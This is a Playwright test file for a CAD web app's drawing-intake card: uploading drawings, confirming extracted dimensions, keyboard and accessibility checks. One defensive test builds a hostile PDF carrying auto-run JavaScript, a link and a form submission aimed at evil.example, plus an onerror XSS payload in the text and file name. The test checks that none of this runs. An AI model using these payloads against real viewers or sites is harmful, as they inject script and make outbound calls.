import AxeBuilder from "@axe-core/playwright";
import { mkdirSync, readFileSync } from "node:fs";
import { resolve } from "node:path";
import { expect, test, type Locator, type Page } from "@playwright/test";

// Drawing to CAD in the browser (F34) on the real API: MockAdapter, real job, real reading of the file. The scripted model
// finds no dimension in the text, so every value on the plan comes from the drawing or from an answer.
test.use({ reducedMotion: "reduce", viewport: { width: 1280, height: 900 } });
test.describe.configure({ mode: "parallel" });

const FIXTURES = resolve(import.meta.dirname, "../../../tests/fixtures/drawing_intake");
const PLATE = resolve(FIXTURES, "flagship_plate.pdf");
const PICTURES = process.env.F34_PICTURES; // a folder: screenshots for the design review, no baselines
let n = 0;

async function signUp(page: Page) {
  await page.goto("/register");
  await page.getByLabel("Name").fill("Ada");
  await page.getByLabel("Email").fill(`draw${Date.now()}${test.info().parallelIndex}${n++}@example.com`);
  await page.getByLabel("Password").fill("correct horse battery");
  await page.getByRole("button", { name: /create account|register|sign up/i }).click();
  await expect(page.getByRole("heading", { level: 1, name: "What are we designing today?" })).toBeVisible();
}
const picture = async (page: Page, name: string) => {
  if (!PICTURES) return;
  mkdirSync(PICTURES, { recursive: true });
  await page.screenshot({ path: resolve(PICTURES, `${name}.png`) });
};
const card = (page: Page) => page.getByRole("group", { name: "Values from the drawing" });
const plan = (page: Page) => page.getByRole("region", { name: "Plan" });
const go = (page: Page) => card(page).getByRole("button", { name: "Continue" });
const row = (page: Page, text: string) => card(page).getByRole("listitem").filter({ hasText: `“${text}”` });
const sheet = (page: Page) => card(page).getByRole("img", { name: /^Drawing / });

async function attach(page: Page, file: string | { name: string; mimeType: string; buffer: Buffer }) {
  await page.getByTestId("drawing-file").setInputFiles(file);
  await expect(page.getByTestId("attached")).toHaveAttribute("data-state", "ready", { timeout: 30_000 });
}
async function toCard(page: Page, file: Parameters<typeof attach>[1] = PLATE) {
  await signUp(page);
  await attach(page, file);
  await page.getByRole("button", { name: "Send" }).click();
  await expect(card(page)).toBeVisible();
}
const choose = (of: Locator, name: string) => of.getByRole("radio", { name, exact: true }).check();
async function useAs(page: Page, text: string, nth: number, role: string) {
  const others = card(page).locator("details");
  if (!(await others.evaluate((d) => (d as HTMLDetailsElement).open))) await others.locator("summary").click();
  await row(page, text).nth(nth).getByLabel("Used as").selectOption({ label: role });
}
async function answer(page: Page, values: Record<string, string>) {
  await expect(page.getByRole("group", { name: "Question" }).last()).toBeVisible();
  for (const [field, value] of Object.entries(values)) await page.locator(`input[id$="-${field}"]`).fill(value);
  await page.getByRole("button", { name: "Answer" }).click();
}

test("from the attached PDF to a saved revision, with every value confirmed or given by the person", async ({ page }) => {
  await signUp(page);
  await page.getByRole("button", { name: "Attach" }).click();
  const choosing = page.waitForEvent("filechooser");
  await page.getByRole("menuitem", { name: "Drawing (PDF, PNG or JPEG)" }).click();
  await (await choosing).setFiles(PLATE);
  const chip = page.getByTestId("attached");
  await expect(chip).toContainText("flagship_plate.pdf");
  await expect(chip).toContainText("values found", { timeout: 30_000 });
  await expect(page.getByLabel("Describe a part or a change")).toHaveValue("Create a mounting plate from the attached drawing.");
  await page.getByRole("button", { name: "Send" }).click();

  await expect(card(page)).toBeVisible();
  await expect(sheet(page)).toBeVisible();
  await expect(page.getByTestId("announcer")).toHaveText("Check the values read from the drawing.");
  await expect(plan(page)).toHaveCount(0);
  await choose(row(page, "120.00"), "Confirm");
  await expect(go(page)).toBeDisabled(); // one value is still open
  await expect(plan(page)).toHaveCount(0);
  await choose(row(page, "Ø6.00").first(), "Confirm");
  await useAs(page, "80.00", 0, "Plate width");
  await useAs(page, "10.00", 0, "Plate thickness");
  await go(page).click();

  await expect(card(page)).toContainText("Plate width: 80.00 mm, confirmed by you");
  await answer(page, { hole_count: "4", hole_edge_offset: "10 mm", hole_reference: "corner" });
  await expect(plan(page)).toBeVisible();
  for (const [name, value] of [["Plate length", "120.00 mm"], ["Plate width", "80.00 mm"], ["Plate thickness", "10.00 mm"], ["Hole diameter", "6.00 mm"]] as const) {
    const line = plan(page).locator(".param").filter({ hasText: name });
    await expect(line).toContainText(value);
    await expect(line).toContainText("Confirmed by you from the drawing");
  }
  await expect(plan(page).getByText(/^(Assumed|Extracted from your message)$/)).toHaveCount(0);
  await plan(page).getByRole("button", { name: "Approve and run" }).click();
  await expect(page.getByRole("region", { name: "Validation" })).toBeVisible();
  await expect(page.getByRole("log").getByText(/Saved as revision r0001/)).toBeVisible();

  // The project page lists the drawing; after it is deleted the finished request keeps its values and says so.
  const chat = page.url();
  await page.goto("/projects");
  await page.getByRole("main").getByRole("link", { name: "My designs" }).click();
  const list = page.getByRole("region", { name: "Uploaded drawings" });
  await expect(list).toContainText("flagship_plate.pdf");
  await list.getByRole("button", { name: "Open flagship_plate.pdf" }).click();
  await expect(page.getByRole("dialog").getByRole("img", { name: /^Drawing / })).toBeVisible();
  await picture(page, "project-open");
  await page.getByRole("dialog").getByRole("button", { name: "Close" }).click();
  await list.getByRole("button", { name: "Delete flagship_plate.pdf" }).click();
  await page.getByRole("dialog").getByRole("button", { name: "Delete drawing" }).click();
  await expect(list).toContainText("No uploaded drawings.");
  await page.goto(chat);
  await expect(plan(page).getByTestId("plan-drawing")).toContainText("original deleted");
  await expect(plan(page)).toContainText("120.00 mm");
});

test("a rejected value becomes a question, never a default", async ({ page }) => {
  await toCard(page);
  await choose(row(page, "120.00"), "Reject");
  await choose(row(page, "Ø6.00").first(), "Edit");
  await row(page, "Ø6.00").first().getByLabel("Right value (mm)").fill("6,5");
  await expect(go(page)).toBeDisabled();
  await row(page, "Ø6.00").first().getByLabel("Right value (mm)").fill("6.5");
  await go(page).click();
  const asked = page.getByRole("group", { name: "Question" });
  await expect(asked).toBeVisible();
  await expect(page.locator('input[id$="-plate_length"]')).toBeVisible();
  await expect(page.locator('input[id$="-hole_diameter"]')).toHaveCount(0);
  await expect(plan(page)).toHaveCount(0);
});

test("two values for one role are named before sending, and a refusal of the server keeps the entries", async ({ page }) => {
  await toCard(page);
  await choose(row(page, "120.00"), "Confirm");
  await choose(row(page, "Ø6.00").first(), "Confirm");
  await useAs(page, "80.00", 0, "Plate length");
  await expect(card(page).getByRole("alert")).toContainText("Plate length has two different values");
  await expect(go(page)).toBeDisabled();
  await useAs(page, "80.00", 0, "Plate width");
  // The page is made to send what its own check would stop, so the answer comes from the server.
  await page.route("**/drawing-confirmations", async (route) => {
    const body = route.request().postDataJSON() as { confirmations: { item_id: string; field?: string }[] };
    for (const c of body.confirmations) if (c.field === "plate_width") c.field = "plate_length";
    await route.continue({ postData: JSON.stringify(body) });
  });
  await go(page).click();
  await expect(card(page).getByRole("alert")).toContainText("Two different values are confirmed for plate length");
  await expect(row(page, "120.00").getByRole("radio", { name: "Confirm" })).toBeChecked();
  await expect(card(page)).toHaveCount(1);
  await expect(plan(page)).toHaveCount(0);
  await page.unroute("**/drawing-confirmations");
  await go(page).click();
  await expect(card(page)).toContainText("Plate width: 80.00 mm, confirmed by you");
});

test("a waiting card is there again after a reload, and cancelling runs nothing", async ({ page }) => {
  await toCard(page);
  await expect(page).toHaveURL(/\/c\/conv_/);
  await page.reload();
  await expect(card(page)).toBeVisible();
  await expect(sheet(page)).toBeVisible();
  await expect(go(page)).toBeDisabled();
  await card(page).getByRole("button", { name: "Cancel request" }).click();
  await expect(card(page)).toContainText("Cancelled by you.");
  await expect(plan(page)).toHaveCount(0);
});

test("the card works with the keyboard alone, and the list and the marks point at each other", async ({ page }) => {
  await toCard(page);
  await expect(sheet(page)).toBeVisible();
  const first = row(page, "120.00");
  await first.getByRole("radio", { name: "Confirm" }).focus();
  await page.keyboard.press("Space");
  await expect(first.getByRole("radio", { name: "Confirm" })).toBeChecked();
  await expect(card(page).locator(".mark--active")).toHaveAttribute("aria-label", "Value 1 on the drawing: 120.00");
  await page.keyboard.press("Tab"); // Used as
  await page.keyboard.press("Tab"); // the next value
  await page.keyboard.press("Space");
  await expect(row(page, "Ø6.00").first().getByRole("radio", { name: "Confirm" })).toBeChecked();
  await expect(card(page).locator(".mark--active")).toHaveAttribute("aria-label", "Value 2 on the drawing: Ø6.00");
  await page.keyboard.press("Tab");
  await page.keyboard.press("Tab");
  await expect(card(page).locator("summary")).toBeFocused();
  await page.keyboard.press("Enter");
  await expect(row(page, "80.00")).toBeVisible();
  await go(page).focus();
  await page.keyboard.press("Enter");
  await expect(card(page)).toContainText("Plate length: 120.00 mm, confirmed by you");
});

test("a file that cannot be read says why, and is not left out silently", async ({ page }) => {
  await signUp(page);
  await page.getByTestId("drawing-file").setInputFiles({ name: "notes.pdf", mimeType: "application/pdf", buffer: Buffer.from("%PDF-1.4\n%%EOF") });
  await expect(page.getByTestId("attached")).toHaveAttribute("data-state", "failed", { timeout: 30_000 });
  await expect(page.getByTestId("attached")).toContainText("PDF");
  await page.getByLabel("Describe a part or a change").fill("Create a mounting plate from the attached drawing.");
  await expect(page.getByRole("button", { name: "Send" })).toBeDisabled();
  await page.getByRole("button", { name: "Remove notes.pdf" }).click();
  await expect(page.getByRole("button", { name: "Send" })).toBeEnabled();
});

for (const theme of ["light", "dark"] as const) {
  for (const width of [390, 1024, 1280]) {
    test(`the card at ${width} px in ${theme}: axe clean, nothing wider than the page`, async ({ page }) => {
      await page.addInitScript((t) => localStorage.setItem("cadstudio.theme", t), theme);
      await toCard(page);
      await page.setViewportSize({ width, height: 900 });
      await expect(sheet(page)).toBeVisible();
      await expect(card(page).locator(".mark").first()).toBeVisible();
      await card(page).locator("summary").click();
      await choose(row(page, "Ø6.00").first(), "Edit");
      const wide = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
      expect(wide).toBeLessThanOrEqual(0);
      // The whole page with the tags every other screen is checked with, and the new card with the stricter ones too.
      const all = await new AxeBuilder({ page }).withTags(["wcag2a", "wcag2aa"]).analyze();
      const strict = await new AxeBuilder({ page }).include(".card--intake").withTags(["wcag21a", "wcag21aa", "best-practice"]).analyze();
      expect([...all.violations, ...strict.violations].map((v) => `${v.id}: ${v.nodes.map((x) => x.target).join(" | ")}`)).toEqual([]);
      const boxes = await card(page).evaluate((el) => {
        const at = (s: string) => el.querySelector(s)!.getBoundingClientRect();
        return { source: at(".intake__source").toJSON() as DOMRect, values: at(".intake__values").toJSON() as DOMRect };
      });
      if (width < 900) expect(boxes.source.bottom).toBeLessThanOrEqual(boxes.values.top);
      else expect(boxes.source.right).toBeLessThanOrEqual(boxes.values.left);
      await card(page).evaluate((el) => el.scrollIntoView({ block: "start" }));
      await picture(page, `card-${width}-${theme}`);
      // Zoomed in, the page of the app does not grow, and the chosen value is in view inside the frame.
      for (let i = 0; i < 3; i++) await card(page).getByRole("button", { name: "Zoom in" }).click();
      await expect(card(page).locator(".mark--active")).toBeInViewport();
      expect(await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth)).toBeLessThanOrEqual(0);
      await page.waitForTimeout(400); // the sharper drawing
      await picture(page, `card-${width}-${theme}-zoom`);
    });
  }
}

/** One page with the dimensions of a plate, a script that runs on opening, a link and a form that sends to another address. */
function hostilePdf(): Buffer {
  const text = "BT /F1 14 Tf 60 300 Td (units mm) Tj 0 -40 Td (120.00) Tj 0 -40 Td (<img src=x onerror=alert\\(1\\)>) Tj ET";
  const js = "app.alert('ran'); app.launchURL('http://evil.example/js', true);";
  const objects = [
    `<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (${js.replace(/[()]/g, "\\$&")}) >> /AcroForm << /Fields [7 0 R] >> >>`,
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 600 400] /Contents 5 0 R /Resources << /Font << /F1 4 0 R >> >> /Annots [6 0 R 7 0 R] >>",
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    `<< /Length ${text.length} >>\nstream\n${text}\nendstream`,
    "<< /Type /Annot /Subtype /Link /Rect [0 0 600 400] /A << /S /URI /URI (http://evil.example/link) >> >>",
    "<< /Type /Annot /Subtype /Widget /FT /Btn /Ff 65536 /T (go) /Rect [0 0 600 400] /A << /S /SubmitForm /F (http://evil.example/form) >> >>",
  ];
  let out = "%PDF-1.7\n";
  const offsets = objects.map((body, i) => {
    const at = out.length;
    out += `${i + 1} 0 obj\n${body}\nendobj\n`;
    return at;
  });
  const start = out.length;
  out += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((o) => `${String(o).padStart(10, "0")} 00000 n \n`).join("")}trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${start}\n%%EOF\n`;
  return Buffer.from(out, "latin1");
}

test("a PDF with a script, a link and a form runs nothing, opens nothing and loads nothing from outside", async ({ page, context }) => {
  const outside: string[] = [];
  const opened: string[] = [];
  context.on("request", (r) => { if (/^(https?|wss?):/.test(r.url()) && new URL(r.url()).hostname !== "127.0.0.1") outside.push(r.url()); });
  context.on("page", (p) => opened.push(p.url()));
  page.on("dialog", (d) => { opened.push(d.message()); void d.dismiss(); });
  await toCard(page, { name: "<img src=x onerror=alert(2)>.pdf", mimeType: "application/pdf", buffer: hostilePdf() });
  await expect(sheet(page)).toBeVisible();
  await expect(card(page).locator(".mark").first()).toBeVisible();
  const url = page.url();
  const box = (await sheet(page).boundingBox())!;
  await page.mouse.click(box.x + box.width * 0.8, box.y + box.height * 0.8); // on the link and on the form button
  await page.waitForTimeout(500);
  expect({ outside, opened, url: page.url() }).toEqual({ outside: [], opened: [], url });
  await expect(card(page).locator("a, iframe, input[type=submit], img")).toHaveCount(0);
});

test("the PDF library is not loaded before a PDF is shown", async ({ page }) => {
  const loaded: string[] = [];
  page.on("request", (r) => { if (/PdfPage|pdf\.worker/.test(r.url())) loaded.push(r.url()); });
  await signUp(page);
  await attach(page, PLATE);
  expect(loaded).toEqual([]);
  await page.getByRole("button", { name: "Send" }).click();
  await expect(sheet(page)).toBeVisible();
  await expect.poll(() => loaded.length).toBeGreaterThan(0);
});

test("a PNG is read and shown too", async ({ page }) => {
  await toCard(page, { name: "plate.png", mimeType: "image/png", buffer: readFileSync(resolve(FIXTURES, "flagship_plate_200dpi.png")) });
  await expect(sheet(page)).toBeVisible();
  await expect(card(page).locator(".mark").first()).toBeVisible();
  await expect(card(page)).toContainText("% sure of the characters");
});
